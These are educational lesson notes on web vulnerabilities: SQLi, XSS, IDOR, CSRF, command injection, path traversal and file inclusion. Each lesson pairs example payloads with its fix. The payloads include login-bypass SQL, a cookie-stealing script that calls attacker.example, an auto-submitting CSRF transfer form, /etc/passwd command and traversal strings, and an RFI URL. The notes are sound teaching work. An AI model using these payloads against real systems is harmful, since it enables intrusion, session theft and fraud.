# How Each Attack Works — Lesson Notes

Plain-language explanations of each topic in the cybersecurity learning priority order, written as the topics are discussed in the "cyber security learning" chat. One lesson per topic, in priority order: what the attack is, how it is done (with whole example inputs/queries), what it achieves, and the fix.

These notes are companions to the lab files in `../104-labs/` and the order in `../PRIORITY_ORDER.md`. All examples are for isolated lab environments only (your own VMs / lab apps), never real systems.

Lessons are appended here as they are discussed, and this file is pushed after each new explanation.

---

## Lesson 1 — SQL Injection

**What it is**
A flaw where user input is pasted directly into a SQL query, so the database treats the attacker's *data* as *code*. The query's logic changes.

Vulnerable, in one line:
```sql
SELECT * FROM users WHERE username = '$input' AND password = '$pw'
```
The root cause is not "bad input" — it's building queries by string concatenation instead of separating code from data.

**How people do it**
1. **Find an input** that reaches a query — login form, search box, URL parameter, ID field.
2. **Test with a `'`** — if the page errors, hangs, or behaves differently, the input is probably reaching SQL unsanitised.
3. **Change the logic** — the classic login bypass:
   ```
   admin' OR '1'='1 --
   ```
   The query becomes "username is admin OR true" — the password check is commented out, and it logs in as admin.
4. **Extract data, if they go further** — `UNION SELECT` tacks a second query onto the first, so results from other tables (usernames, password hashes) come back in the normal page output. First they count columns with `ORDER BY` until it breaks.
5. **Blind version** — when no data is shown, they ask the database yes/no questions (`AND '1'='1` vs `AND '1'='2`) and read the answer from page differences or response timing, extracting data one bit at a time. Slow, but it works.
6. **Automated** — in a lab, tools like sqlmap do steps 2–5 automatically against the target you give it.

**Impact**
Bypass authentication, read/modify/delete the whole database, sometimes escalate to running OS commands — all through a normal input field.

### Whole malicious queries

In every case there are 3 things: the code's template, the attacker's input, and the **final query that actually runs**.

**1. Login bypass**

Code builds this by joining strings:
```sql
SELECT * FROM users WHERE username = '<INPUT>' AND password = '<INPUT>'
```

Attacker types as username: `admin' OR '1'='1 -- ` and any password.

**Final query the database runs:**
```sql
SELECT * FROM users WHERE username = 'admin' OR '1'='1 -- ' AND password = 'anything'
```
Everything after `--` is a comment, so the password check is gone. `'1'='1'` is always true, so the first user row — admin — comes back. Logged in, no password.

**2. UNION extraction — reading other tables**

A product search normally runs:
```sql
SELECT name, price FROM products WHERE category = '<INPUT>'
```

Attacker input: `' UNION SELECT username, password FROM users -- `

**Final query:**
```sql
SELECT name, price FROM products WHERE category = '' 
UNION SELECT username, password FROM users -- '
```
Two queries glued into one result set. The page that was supposed to show product names and prices now shows usernames in the "name" column and password hashes in the "price" column. This is why the attacker first counts columns with `ORDER BY 1, 2, 3...` until it errors — a UNION only works if both sides have the **same number of columns**.

**3. Blind — asking yes/no questions**

No data is displayed, so they make the *page behaviour* answer:
```sql
SELECT * FROM products WHERE id = 1 AND SUBSTRING((SELECT password FROM users WHERE username='admin'),1,1) = 'a'
```
If the page loads normally, the first character of admin's password **is** `a`. If it's empty/different, try `b`, `c`... One character at a time, thousands of requests — this is what sqlmap automates in a lab.

**4. Destruction — the one that often *doesn't* work**

```sql
SELECT * FROM products WHERE id = 1; DROP TABLE users; -- 
```
This needs "stacked queries" — most modern database drivers refuse to run two statements in one call, so this usually fails. The realistic damage is reading and modifying data through the one query you're given, not DROP TABLE movie-style.

### Prepared statements — what "structure sent separately" actually means

With string joining, there is **one trip** to the database, carrying **one mixed string**. The database receives it and has to parse the whole thing fresh — it cannot tell which parts the programmer wrote and which parts the user typed. That's the entire vulnerability.

A prepared statement makes it **two trips, with two different kinds of thing:**

**Trip 1 — Prepare (structure only, no data):**
```sql
SELECT * FROM users WHERE username = ? AND password = ?
```
The database parses this *now*, builds the query plan, and locks it: "a SELECT, on users, with exactly two filters." The `?` are placeholders — slots for values, **not** slots for code. This plan cannot change afterwards.

**Trip 2 — Execute (data only, no structure):**
The driver sends the two values separately, tagged as pure data: username = `admin' OR '1'='1 -- `, password = `anything`.

The database drops them into the slots **without re-parsing them**. That attack string is compared, character by character, against usernames in the table. No user has that literal name, so: 0 rows, login fails. The quote, the OR, the `--` are just letters inside a value — like searching for a book literally titled "SQL" doesn't run SQL.

In code — Python:
```python
# Vulnerable: you build the query text
query = "SELECT * FROM users WHERE username = '" + username + "'"

# Fixed: template with ?, values passed separately
cursor.execute("SELECT * FROM users WHERE username = ? AND password = ?", (username, password))
```
Java is the same idea: `PreparedStatement` with `setString(1, username)`.

**Why not just escape the quotes?** Because escaping is you trying to guess every trick — encodings, backslashes, database-specific quirks — and getting it right in every query forever. A prepared statement doesn't sanitise the input at all; it makes the input *incapable* of being code, by design. That's why it's the fix and escaping isn't.

---

## Lesson 2 — Cross-Site Scripting (XSS)

**What it is**
The same root idea as SQL Injection, one layer up. There, user data became SQL code in the *database*. Here, user data becomes JavaScript/HTML code in **another user's browser**.

A site takes your input and prints it back into a page without encoding it:
```html
<p>Welcome, <INPUT></p>
```
The browser can't tell which parts the site wrote and which parts the attacker typed — so it runs all of it.

**The 3 types — this is the whole classification**

**1. Reflected XSS** — payload bounces off the server, once
Search page prints your search term back:
```
https://example.com/search?q=<script>alert(1)</script>
```
Final HTML the victim's browser receives:
```html
<p>Results for: <script>alert(1)</script></p>
```
The script runs immediately. But the attacker has to get the victim to click that crafted link — it's not stored anywhere.

**2. Stored XSS** — the dangerous one, payload saved in the database
Attacker posts a comment:
```html
Great post! <script>fetch('https://attacker.example/steal?c=' + document.cookie)</script>
```
That comment is saved. Now **every** visitor to that page gets the attacker's script in their browser, running as if the site itself wrote it — because as far as the browser is concerned, it did. This is how session cookies get stolen and accounts get taken over without passwords. One payload, many victims, no link-clicking needed.

**3. DOM-based XSS** — never touches the server
JavaScript on the page itself takes something from the URL and writes it into the page unsafely:
```javascript
document.getElementById('name').innerHTML = location.hash.slice(1)
```
Visiting `example.com/page#<img src=x onerror=alert(1)>` runs it, purely in the browser. Server logs show nothing — which is why this type is missed most.

**How people do it, step by step**
1. Find a place input is shown back — search box, comment, profile name, error message.
2. Test: type `<b>hello</b>`. If it shows **bold**, your input is being treated as HTML, not text.
3. Escalate from HTML to script: `<script>` is often filtered, so the common test payload is an event handler, which usually isn't:
   ```html
   <img src=x onerror=alert(1)>
   ```
   No valid image → error fires → JavaScript runs.
4. Swap `alert(1)` — just the lab proof-of-concept — for the real payload: steal the session cookie, make requests as the victim, deface the page, redirect to a fake login.

**Impact**
Anything JavaScript in that page can do, the attacker can do *as the victim*: read the page, send requests with the victim's login, change content they see. It does **not** directly attack the server — it attacks everyone who uses the site.

**The fix — output encoding, the XSS version of prepared statements**

Same principle as SQL: **separate code from data, at the point of output.**

When printing user data into HTML, encode it so the browser treats it as *text to display*, never *markup to parse*:
```
Attacker typed:  <script>alert(1)</script>
Encoded output:  &lt;script&gt;alert(1)&lt;/script&gt;
Browser shows:   <script>alert(1)</script>   ← as harmless visible text
```
In practice:
- **Use a framework's automatic escaping** — React, Angular, and template engines like Jinja/Thymeleaf encode by default. XSS usually appears where someone bypassed it on purpose, e.g. React's `dangerouslySetInnerHTML` or writing `.innerHTML` by hand.
- **Never put user data into `.innerHTML`** — use `.textContent`, which can only ever be text.
- **Defence in depth:** `HttpOnly` cookies, so even a successful XSS can't read the session cookie with JavaScript, and a Content Security Policy (CSP) header that refuses inline scripts.

Escaping on *input* is not the fix, for the same reason as SQL: you can't guess every encoding and context. Encode on *output*, in the right context — HTML, attribute, and JavaScript contexts each need different encoding.

Notice the pattern across both labs so far: **injection = data crossing a boundary and being parsed as code.** SQLi was the database boundary, XSS is the browser boundary. #3 IDOR, next, breaks that pattern — no code injection at all.

---

## Lesson 3 — Broken Access Control / IDOR

**What it is**
No injection here — nothing becomes code. The flaw is a **missing check**.

The server checks *who you are* (authentication) but not *whether this thing belongs to you* (authorisation).

- **Broken Access Control** = the general category: users can act outside their permission — view, edit, delete, or use functions they shouldn't.
- **IDOR** = Insecure Direct Object Reference, the most common form: the app puts a direct ID in the URL/request, and changing that ID gives you someone else's object.

**How people do it — the whole attack is changing one number**

You're logged in as user 1001. Your invoice:
```
GET /invoices/1001
```
You change it by hand:
```
GET /invoices/1002
```
And you get **another customer's invoice** — name, address, amounts.

The server's logic was, in effect:
```python
# Vulnerable: logged in? yes. Then serve whatever ID was asked for.
invoice = db.get_invoice(request.id)
return invoice
```
It never asked: *does invoice 1002 belong to the logged-in user?*

Other shapes of the same flaw:
```
/download?file=report-4821.pdf      → change to report-4822.pdf
/api/users/57/profile   (PUT)       → change 57 to 58, edit someone else's profile
GET /admin/deleteUser?id=57         → a normal user calling an admin-only function directly
```

**Two directions**
- **Horizontal** — same level, other person: user → another user's data. This is IDOR above.
- **Vertical** — upward: normal user → admin function, just by knowing/guessing the URL, because the server only hid the button in the UI instead of checking the role on the server. Hiding a link is not access control.

**How it's found**
Log in, use the app normally, note every ID in URLs, request bodies, and API calls. Then replay those requests with a neighbouring ID — 1002, 1000, someone else's — while still logged in as yourself. If it works, it's IDOR. Attackers automate this and walk 1001, 1002, 1003... harvesting the whole database one legitimate-looking request at a time. No payload, no error, nothing suspicious in the logs except the pattern.

**Impact**
Mass data exposure — invoices, medical records, private files, account takeover if the object is a password-reset or profile — and it's OWASP's #1 category in recent Top 10 lists, above injection, because it's everywhere in APIs.

**The fix — check ownership on the server, on every request**
```python
# Fixed: the object must belong to the caller
invoice = db.get_invoice(request.id)
if invoice.owner_id != current_user.id:
    return 403 Forbidden
return invoice
```
Three rules that cover it:
1. **Authorise every request on the server** — not in the UI, not by hiding IDs. If the check isn't in the backend code path, it doesn't exist.
2. **Deny by default** — a function or object is off-limits unless a rule explicitly allows that user/role.
3. **Check the role for functions, the owner for objects** — admin endpoints verify `is_admin`, object endpoints verify ownership.

**What is *not* a fix:** using random UUIDs instead of 1001, 1002. That makes IDs hard to *guess* — and it's good practice — but if a UUID leaks anywhere, there's still no check behind it. Obscurity slows the attack; authorisation stops it. Same lesson as before, in a new form: escaping/guessing games lose, a structural check wins.

Pattern so far: SQLi and XSS were *data parsed as code*. IDOR is different — the code runs exactly as written, it just never asked the one question that mattered.

---

## Lesson 4 — Cross-Site Request Forgery (CSRF)

**What it is**
The attacker doesn't steal your login or inject code. They **borrow your browser**.

You're logged into your bank. Your browser holds a session cookie, and it sends that cookie **automatically** with every request to the bank — no matter which site triggered the request. CSRF exploits exactly that: a malicious site makes *your* browser send a request to the bank, and the bank sees your cookie and treats it as your action.

You never clicked anything on the bank's site. You just visited the wrong page while logged in.

**How people do it**

Your bank's transfer form normally sends:
```
POST /transfer   to=alice&amount=100      Cookie: session=YOURS
```

Attacker's page, which you visit in another tab, contains this:
```html
<form action="https://bank.example/transfer" method="POST" id="f">
  <input type="hidden" name="to" value="attacker">
  <input type="hidden" name="amount" value="5000">
</form>
<script>document.getElementById('f').submit()</script>
```

Page loads → form auto-submits → **your browser** sends the POST to the bank **with your session cookie attached** → bank executes a $5000 transfer to the attacker. From the bank's logs, it's indistinguishable from you doing it.

The GET version is even simpler — if a site (wrongly) changes state on a GET, one image tag is enough:
```html
<img src="https://bank.example/transfer?to=attacker&amount=5000">
```
Browser loads the "image" → sends the request with cookies → transfer happens. The image is broken; the damage is done.

Common real targets: change the account email (then reset the password), change password directly, add an admin user, transfer funds, place an order.

**Three conditions — all must hold**
1. You're **logged in** to the target site with cookie-based authentication.
2. The action is **predictable** — the attacker knows the URL and all parameters in advance, nothing secret is required.
3. The site **doesn't verify the request really came from its own pages**.

Remove any one and CSRF fails.

**What the attacker can't do**
Read the response. The same-origin policy blocks their page from *seeing* what the bank returned. They don't need to — they fire blind and check their own bank balance later. CSRF is write-only, and that's enough.

**CSRF vs XSS — don't mix them**
- **XSS:** attacker's *code runs* inside the trusted site.
- **CSRF:** attacker's site *triggers a request*; no code runs on the target site, and no data is read back.
XSS is strictly stronger — a site with XSS doesn't need CSRF, the script can just do everything directly.

**The fix — prove the request came from your own page**

**1. Anti-CSRF token (the main fix).** When the server renders your transfer form, it embeds a secret, random, per-session value:
```html
<input type="hidden" name="csrf_token" value="a8f3...random...">
```
Every state-changing request must include it, and the server checks it. The attacker's auto-submitted form **doesn't know your token** — and can't read it, because reading it would require reading the bank's page from their site, which the same-origin policy forbids. Forgery fails the check. Notice the pattern again: a secret the attacker cannot predict or read, checked on the server.

**2. SameSite cookies (browser-level defence).** Mark the session cookie:
```
Set-Cookie: session=...; SameSite=Lax
```
Now the browser **refuses to send the cookie at all** on cross-site POSTs. The forged request arrives with no login — dead. `Strict` is stronger still.

**3. Supporting checks:** verify `Origin`/`Referer` headers on sensitive requests, require re-entering the password for critical actions, and never change state on a GET request — GETs must only read.

Token-based APIs using an `Authorization` header instead of cookies are largely immune by design: a foreign site can't add your custom header, and there's no cookie to auto-send.

---

## Lesson 5 — OS Command Injection

**What it is**
Back to injection, third boundary. SQLi: data became SQL in the *database*. XSS: data became JavaScript in the *browser*. This time: data becomes a **command in the operating system shell** on the server.

It happens when an app runs a system command using user input joined into a string:
```python
os.system("ping -c 1 " + user_input)   # a "ping this host" feature
```
The shell can't tell which part the programmer wrote and which part you typed. It just runs the whole line.

**How people do it — the shell separators are the whole trick**

Normal input: `127.0.0.1`
Final command that runs:
```bash
ping -c 1 127.0.0.1
```

Attacker input: `127.0.0.1; cat /etc/passwd`
**Final command:**
```bash
ping -c 1 127.0.0.1; cat /etc/passwd
```
The `;` means "first command finished, run a second one." The server pings, then prints its password file into the response.

The separator family — all do the same job in different situations:
```
; cat /etc/passwd        run after, whatever happened
&& cat /etc/passwd       run only if the first command succeeded
|| cat /etc/passwd       run only if the first command failed
| cat /etc/passwd        pipe the first command's output into a second command
`cat /etc/passwd`        backticks: run this first, insert its output
$(cat /etc/passwd)       same as backticks, modern form
%0a cat /etc/passwd      a newline in the input — a new line is a new command
```

So the classic probe for a filename field:
```
Input:  report.pdf; id
Runs:   ls report.pdf; id     → output includes "uid=33(www-data)" — proof it executed
```
Once `id` runs, anything the web-server user can do, the attacker can do: `whoami`, read config files and secrets, download a script from their server and run it, or get an interactive session on the server. At that point it's not a web bug anymore — it's **remote code execution (RCE)**, the most severe class in this whole list. That's why command injection ranks above many flashier bugs.

**Blind version**
If command output isn't shown on the page, they prove it with time or with a callback:
```
127.0.0.1; sleep 10
```
Page takes 10 extra seconds → the command ran. Or a request to an attacker-controlled server — if their server logs a hit, it ran.

**Where it hides in real code**
Any feature that shells out: ping/traceroute tools, image converters (`convert`), PDF generators, `ffmpeg` for uploads, unzip, backup scripts, git operations, DNS lookups. The input is often a filename, not an obvious "command" field — that's what makes it easy to miss in review.

**The fix — same pattern, third time: separate code from data**

**1. Don't use a shell at all (the real fix).** Call the program directly with the arguments as a **list**, never as one joined string:
```python
# Vulnerable: one string, parsed by a shell
os.system("ping -c 1 " + host)

# Fixed: program + argument list, no shell involved
subprocess.run(["ping", "-c", "1", host], shell=False)
```
With `shell=False`, the input `127.0.0.1; cat /etc/passwd` is passed as **one single argument** — a (nonsense) hostname to ping. The `;` is never interpreted, because there is no shell there to interpret it. It's the prepared-statement idea again: the command is fixed in advance, the data can only ever fill a value slot.

**2. Avoid the command entirely if a library exists** — use your language's DNS, image, or archive library instead of shelling out to `nslookup`, `convert`, `unzip`.

**3. If a shell is truly unavoidable:** strict **allowlist** validation — e.g. input must match `^[a-z0-9.-]+$` for a hostname — plus run the app as a low-privilege user, so even a successful injection lands in a small box. Blocklists of `; & | $` fail the same way SQL escaping did: encodings and shell quirks always leave a gap.

Notice the thread through #1, #2, and #5: **every injection is one bug** — untrusted data crossing into an interpreter that parses it as code. Database, browser, shell. Change the interpreter, the payload syntax changes, the fix principle doesn't: *never build the code string out of user data; pass data through a channel that can't become code.*

### Follow-up — how a reverse shell works, conceptually

A "shell" gives the attacker an interactive command prompt *on the server*: type a command, see the output, type the next one. A single injection is one-shot — one command, one output. A shell turns it into a full session.

**Why "reverse"? The connection direction is flipped.** A normal (bind) shell would have the compromised server open a port and *wait* for the attacker to connect in. That usually fails — firewalls block unsolicited *inbound* connections, and the server is often behind NAT with no reachable port. So the direction is flipped:

1. **Attacker listens first** — on their own machine (in the lab, a second VM on the isolated network), a *listener* program sits on a port waiting for a connection.
2. **The injection makes the server call home** — through the command injection flaw, one command runs on the server whose job is: open a network connection *out* to the attacker's listener, and attach a shell to that connection.
3. **The server connects outbound** — firewalls are usually strict about inbound traffic but permissive about **outbound** traffic (servers are expected to fetch updates, call APIs, resolve DNS), so the connection goes out.
4. **The shell's input/output are rewired onto the socket** — the shell doesn't read from a keyboard or write to a screen on the server; it reads from and writes to the *connection*.
5. **The attacker's listener receives a prompt** — commands typed there travel down the socket, the shell on the server executes them, output travels back. Interactive control, with the privileges of whatever account the web app runs as.

**Why it's such an escalation:** one injected command becomes persistent, interactive access. The attacker can explore the filesystem, read config/secrets, look for credentials, and attack other internal machines the server can reach — the server becomes a foothold *inside* the network perimeter. If the app runs as root, the shell is root.

**How defenders catch / stop it:**
- **Egress filtering:** a web server has no business opening raw connections to arbitrary addresses on odd ports. Block outbound except to known destinations, and the "call home" dies.
- **Detection:** a web-server process spawning a shell (`bash`/`sh`) is almost never legitimate — process monitoring flags exactly that parent-child relationship. Outbound connections from the app to unusual ports/IPs are the network-side signal.
- **Containment:** run the app as a low-privilege user in a container with a read-only filesystem and no unnecessary tools. A shell that lands as a powerless user, with nowhere to write, often goes nowhere.
- And the root fix stays the same: no command injection, no first command, no reverse shell.

In the labs this is only ever done between two of your own VMs on the host-only lab network — never against a machine you don't own.

---

## Lesson 6 — Path Traversal / Directory Traversal

**What it is**
Not injection this time — no code is being parsed. The app intends to serve files from **one fixed folder**, and the attacker talks it into stepping **outside** that folder using the path itself.

Vulnerable pattern:
```python
# App intends: only files inside /var/www/files/
open("/var/www/files/" + user_input)
```
Normal input: `report.pdf` → opens `/var/www/files/report.pdf` ✔

**The trick — `../` means "go up one folder"**

Attacker input:
```
../../../../etc/passwd
```
The path the app builds, step by step:
```
/var/www/files/ + ../../../../etc/passwd
/var/www/files/ → /var/www/ → /var/ → / → then into /etc/passwd
```
Final file served: `/etc/passwd` — a file the app never meant to expose. Each `../` climbs one level; attackers just add more than needed (`../../../...`) because extra climbs above root are harmless — you can't go above `/`.

Same attack, other common targets:
```
../../config.py            app config — often holds DB passwords, secret keys
../../.env                 environment file — API keys, tokens
../../../etc/shadow        hashed passwords (needs the app to run as root — rare, but tried)
..\..\..\windows\win.ini   Windows version — backslashes, climbs the same way
```

**Bypasses — why simple filters fail**
Blocking the literal string `../` is the escaping mistake from SQLi all over again. The path gets *decoded/normalised after* your check:
```
..%2f              %2f is an encoded "/"     → becomes ../ after decoding
%2e%2e%2f          encoded dots and slash    → ../
....//             remove "../" once and what's left is still ../
..%252f            double-encoded — decoded twice by different layers → ../
```
Whatever layer finally opens the file sees a clean `../`, even though your filter never did.

**How it's found**
Any parameter that names a file is a suspect: `?file=`, `?page=`, `?download=`, `?template=`, `?lang=` (language files are a classic). The probe is just `../` repeated, watching for a known file's contents — `/etc/passwd` is the favourite proof because it's world-readable on Linux and its format (`root:x:0:0:...`) is unmistakable.

**Impact**
Usually **read-only** — but what you can read is devastating: application source code (which reveals more bugs), config and `.env` files (which hand over database credentials and cloud keys — often total compromise from there), other users' uploaded files, SSH keys. It pairs with #7 File Inclusion, where the traversed-to file doesn't just get *read*, it gets *executed*.

**The fix — three layers, first one is the real one**

**1. Don't let user input be a path at all (best).** Give files IDs and map them server-side:
```python
FILES = {1: "report.pdf", 2: "invoice.pdf"}   # user sends only the number
open("/var/www/files/" + FILES[user_id])
```
The user never supplies a single character of the actual path — there's nothing to traverse with. This is the prepared-statement move again: data selects from a fixed set, it never *becomes* the structure.

**2. If a filename must come from the user: canonicalise, then check the prefix.** Resolve the *final, absolute* path — after all decoding and `../` collapsing — and verify it still starts with your base folder:
```python
path = os.path.realpath(os.path.join(BASE_DIR, user_input))
if not path.startswith(BASE_DIR):   # resolved path escaped — reject
    raise Forbidden
```
Checking the *resolved* path is what defeats the encoding tricks: by this point every `%2e%2e%2f` has already become real `../` and been collapsed, so you're judging the path the OS will actually use.

**3. Containment as backup:** run the app as a low-privilege user that can't read `/etc/shadow` or other apps' configs anyway, and keep secrets out of files reachable near the served folder.

One-line memory hook: **SQLi = data becomes SQL, command injection = data becomes a shell command, path traversal = data becomes a location outside the sandbox you built for it.** The defence is the same instinct every time — the user supplies a *value*, never the *structure*.

---

## Lesson 7 — File Inclusion (LFI / RFI)

**What it is**
Path Traversal's dangerous sibling. Traversal: the app **reads** a file you name. Inclusion: the app **executes** the file you name — it loads it as part of its own code.

Vulnerable pattern, classic in PHP (this bug's home language):
```php
<?php include($_GET['page'] . '.php'); ?>   // a "load this page" feature
```
Normal request: `?page=home` → runs `home.php` ✔

The app takes a filename from you and hands it to the language's `include` — and `include` doesn't display the file, it **runs** it. Whatever you point it at becomes part of the program.

**LFI — Local File Inclusion: pointing it at files already on the server**

```
?page=../../../../etc/passwd
```
Here's the twist vs traversal: `/etc/passwd` isn't PHP, so `include` can't run it — it just dumps it as text. So LFI alone often looks like traversal (file disclosure, source code, configs, `.env`). The escalation is what makes LFI famous:

**Log poisoning — the two-step that turns reading into running:**
1. The server's access log records every request, including your User-Agent. So you send a request with a small PHP snippet hidden in the User-Agent string. That text is now **written into a file on the server** — the log.
2. You include the log file: `?page=../../../../var/log/apache2/access.log`
3. `include` opens the log, finds your snippet among the log lines, and **executes it as PHP**. The surrounding log lines are just printed as garbage; your code runs with the web server's privileges.

Read-access became code execution, using a file the attacker got to write into *indirectly*. Any file whose contents the attacker can influence — logs, uploaded profile pictures with code hidden in metadata, session files — is a candidate for the same trick.

**RFI — Remote File Inclusion: pointing it at a file on the *attacker's* server**

If the app (and PHP config, `allow_url_include`) permits including a URL:
```
?page=http://attacker.example/shell.txt
```
The server fetches a file from the attacker's machine and runs it as its own code. No two-step, no poisoning — direct remote code execution in one request. This is why RFI is rarer today: modern PHP ships with that setting off by default, precisely because of this bug class. LFI needs a chain; RFI needed only a URL.

**LFI vs Traversal — same root, different sink**
```
Traversal:  open("../../etc/passwd")        → file is READ to you
LFI:        include("../../etc/passwd")     → file is RUN by the app (or read if it isn't code)
RFI:        include("http://evil/x.txt")    → attacker's file is RUN by the app
```
One unsanitised filename input, three outcomes depending on which function it lands in. In code review, `include / require / include_once` (PHP), or any dynamic template/module loader fed by user input in other languages, is the red flag — Python and Node have equivalents whenever a user-controlled name decides which module or template gets loaded and executed.

**The fix — same instinct, for the fourth time**

**1. Never let input choose a file to include.** Map a key to a fixed set, exactly like the traversal fix:
```php
$pages = ['home' => 'home.php', 'about' => 'about.php'];
include($pages[$_GET['page']] ?? 'home.php');
```
User supplies a *key*, the server owns the *filenames*. There is no string of theirs in the path at all.

**2. If a name must pass through:** allowlist of permitted filenames only, strip directory components entirely (`basename()` — `../../../../etc/passwd` collapses to just `passwd`, which then doesn't exist in your pages folder), and hard-code the directory and extension yourself.

**3. Kill RFI at the config level:** `allow_url_include = Off` — includes should only ever be local, known files. And run the web server as a user that can't read logs it has no business including, can't read other apps' files, etc. — containment again, so a successful inclusion lands in a small box.

Memory hook for the pair: **#6 Traversal = "show me that file." #7 Inclusion = "run that file."** Same `../` to get there, completely different severity once the file can be one the attacker influenced.

---
